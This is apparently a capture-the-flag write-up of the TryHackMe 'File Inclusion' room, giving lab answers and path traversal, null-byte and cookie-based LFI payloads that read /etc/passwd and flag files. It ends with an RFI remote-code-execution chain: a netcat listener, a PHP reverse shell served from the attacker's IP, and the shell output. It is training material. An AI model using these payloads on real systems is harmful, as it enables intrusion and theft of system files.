---
title: "TryHackMe - File Inclusion"
date: 2026-04-21 12:00:00 +0530
categories: [TryHackMe, Jr Penetration Tester]
tags: [Jr-Penetration-Tester, lfi, rfi]
---
# Task 3 -  Path Traversal

## What function causes path traversal vulnerabilities in PHP?
`file_get_contents`

# Task 4 - Local File Inclusion - LFI

## Give Lab #1 a try to read **/etc/passwd**. What would the request URI be?
![lab1](/assets/img/posts/tryhackme-file-inclusion/lab1.png)
`/lab1.php?file=/etc/passwd`

## In Lab #2, what is the directory specified in the include function?
![lab2](/assets/img/posts/tryhackme-file-inclusion/lab2.png)
we can try to enter a non existent file and read the error and observe the directory is
`includes`

# Task 5 - Local File Inclusion - LFI Continued
## Give Lab #3 a try to read /etc/passwd. What is the request look like?
![lab3](/assets/img/posts/tryhackme-file-inclusion/lab3.png)
entering `?file=../../../../etc/passwd%00` in the browser url gives the file contents

## Which function is causing the directory traversal in Lab #4?
![lab4](/assets/img/posts/tryhackme-file-inclusion/lab4.png)
`file_get_contents`

## Try out Lab #6 and check what is the directory that has to be in the input field?
`THM-profile`

## Try out Lab #6 and read **/etc/os-release**. What is the **VERSION_ID** value?
![lab6](/assets/img/posts/tryhackme-file-inclusion/lab6.png)
1 `../` for `THM-profile`
and 3 `../` for `/var/www/html`
therefore, the `VERSION_ID` value is `12.04`

# Task 8 - Challenge
given url `http://MACHINE_IP/challenges/index.php`
it has 3 challenges
and last is a rce challenge on playground in the labs list
## Capture Flag1 at /etc/flag1

direct access `chall1.php?file=/etc/passwd` doesnt work as its GET so lets try with other methods like POST
![gettopost](/assets/img/posts/tryhackme-file-inclusion/gettopost.png)
now we can access the contents at /etc/flag1
![chall1](/assets/img/posts/tryhackme-file-inclusion/chall1.png)
## Capture Flag2 at /etc/flag2
opening the challenge 2 says
```
Welcome Guest!  
Only admins can access this page!
```
we can now check cookies and request and identify how the web page identifies us as an admin or guest
checking cookies we observe
![guestcookie](/assets/img/posts/tryhackme-file-inclusion/guestcookie.png)
THM cookie with `Guest` value
changing it to `admin` shows content preview of `admin`
which is very unusual
now changing admin to any file we observe this error

`**Warning**: include() [[function.include](http://MACHINE_IP/challenges/function.include)]: Failed opening 'includes/admin/../../../../../etc/flag2.php' for inclusion (include_path='.:/usr/lib/php5.2/lib/php') in **/var/www/html/chall2.php** on line **37**`
now we can try same with %00
`Cookie: TMM=admin/../../../../../etc/flag2%00`

![chall2](/assets/img/posts/tryhackme-file-inclusion/chall2.png)

## Capture Flag3 at /etc/flag3
trying `/challenges/chall3.php?file=../../../../etc/passwd` gives the following error
![chall3error](/assets/img/posts/tryhackme-file-inclusion/chall3error.png)
now in Firefox inspector changing `GET` to `POST` and then intercepting the `POST` request in Burpsuite we observe the url-encoding
`file=..%2F..%2F..%2F..%2Fetc%2Fflag3`
we can change it to
`../../../../etc/flag3%00`
![chall3](/assets/img/posts/tryhackme-file-inclusion/chall3.png)

## Gain RCE in **Lab #Playground** /playground.php with RFI to execute the hostname command. What is the output?
for rce we can make a reverse shell for php from `https://www.revshells.com/`
For demonstration I will choose PHP PentestMonkey as we know the web application is running PHP
starting a listner with
`nc -lnvp 9001`
now i created the shell.php at /tmp so to upload it im starting a python http server at /tmp on port 8000
and then using my tun0 ip
i can paste the following url in the playground text box
`http://TUN0-IP:8000/shell.php`
after that a successful reverse shell would be established

```zsh
❯ nc -lnvp 9001
Listening on 0.0.0.0 9001
Connection received on MACHINE_IP 55808
Linux lfi-vm-thm-f8c5b1a78692 5.15.0-1064-aws #70~20.04.1-Ubuntu SMP Fri Jun 14 15:42:13 UTC 2024 x86_64 x86_64 x86_64 GNU/Linux
 09:50:45 up  2:44,  0 users,  load average: 0.00, 0.00, 0.00
USER     TTY      FROM              LOGIN@   IDLE   JCPU   PCPU WHAT
uid=33(www-data) gid=33(www-data) groups=33(www-data)
sh: 0: can't access tty; job control turned off
$ hostname
lfi-vm-thm-f8c5b1a78692
$ 
```
